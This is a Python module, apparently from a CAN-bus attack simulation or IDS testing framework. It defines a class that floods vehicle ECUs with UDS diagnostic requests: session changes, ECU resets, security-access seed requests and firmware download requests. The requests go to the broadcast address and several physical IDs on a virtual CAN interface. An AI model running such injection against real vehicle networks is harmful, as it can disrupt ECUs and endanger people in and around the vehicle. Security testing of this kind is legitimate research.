"""Diagnostic / UDS Attack - Send UDS service requests to ECUs."""
import time
from typing import List, Optional
from .base_attack import BaseAttack, AttackResult


class DiagnosticAttack(BaseAttack):
    """Send UDS diagnostic service requests to ECUs.

    Simulates an attacker trying to:
    - Reset ECUs (service 0x11)
    - Bypass security access (service 0x27)
    - Download firmware (services 0x34/0x36)

    Uses broadcast ID 0x7DF or targeted IDs 0x7E0-0x7EF.
    """

    # Common UDS service IDs
    UDS_DIAGNOSTIC_SESSION = 0x10
    UDS_ECU_RESET = 0x11
    UDS_SECURITY_ACCESS = 0x27
    UDS_READ_DATA_BY_ID = 0x22
    UDS_WRITE_DATA_BY_ID = 0x2E
    UDS_ROUTINE_CONTROL = 0x31
    UDS_REQUEST_DOWNLOAD = 0x34
    UDS_TRANSFER_DATA = 0x36
    UDS_REQUEST_TRANSFER_EXIT = 0x37

    BROADCAST_ID = 0x7DF
    PHYSICAL_IDS = list(range(0x7E0, 0x7F0))

    def __init__(self, interface: str = "vcan0",
                 target_id: int = 0x7DF,
                 services: Optional[List[int]] = None):
        """Initialize diagnostic attack.

        Args:
            interface: CAN interface name
            target_id: Target ECU ID (default: 0x7DF broadcast)
            services: List of UDS service IDs to try
        """
        super().__init__(interface)
        self.target_id = target_id
        self.services = services or [
            self.UDS_DIAGNOSTIC_SESSION,
            self.UDS_ECU_RESET,
            self.UDS_SECURITY_ACCESS,
            self.UDS_READ_DATA_BY_ID,
            self.UDS_REQUEST_DOWNLOAD,
        ]

    def _build_uds_frame(self, service_id: int, sub_func: int = 0x01,
                         data: bytes = b'') -> bytes:
        """Build ISO-TP single frame with UDS payload.

        Args:
            service_id: UDS service ID
            sub_func: Sub-function parameter
            data: Additional data bytes

        Returns:
            8-byte CAN payload
        """
        payload = bytes([service_id, sub_func]) + data
        payload_len = len(payload)

        if payload_len <= 7:
            # Single Frame: PCI byte = 0x0N where N = payload length
            return bytes([payload_len]) + payload + b'\x00' * (7 - payload_len)
        else:
            # For longer payloads, truncate to SF max
            return bytes([7]) + payload[:7]

    def execute(self, duration_s: float = 5.0) -> AttackResult:
        """Execute diagnostic attack for specified duration.

        Args:
            duration_s: Attack duration in seconds

        Returns:
            AttackResult with attack statistics
        """
        count = 0
        start = time.time()
        end_time = start + duration_s
        all_target_ids = [self.target_id] + self.PHYSICAL_IDS[:4]

        while time.time() < end_time:
            # Try each service on broadcast ID
            for service in self.services:
                data = self._build_uds_frame(service)
                if self._send(self.target_id, data):
                    count += 1
                time.sleep(0.05)  # 50ms between service requests

            # Also try physical addressing for ECU reset
            for phys_id in self.PHYSICAL_IDS[:4]:
                # Try to enter extended diagnostic session
                data = self._build_uds_frame(
                    self.UDS_DIAGNOSTIC_SESSION,
                    sub_func=0x03  # Extended session
                )
                if self._send(phys_id, data):
                    count += 1
                time.sleep(0.02)

                # Try security access
                data = self._build_uds_frame(
                    self.UDS_SECURITY_ACCESS,
                    sub_func=0x01  # Request seed
                )
                if self._send(phys_id, data):
                    count += 1
                time.sleep(0.02)

        services_hex = [f"0x{s:02X}" for s in self.services]

        return AttackResult(
            attack_type="diagnostic",
            start_time=start,
            end_time=time.time(),
            frames_injected=count,
            injected_ids=all_target_ids,
            description=f"UDS diagnostic attack: {count} requests "
                       f"for services {services_hex}"
        )
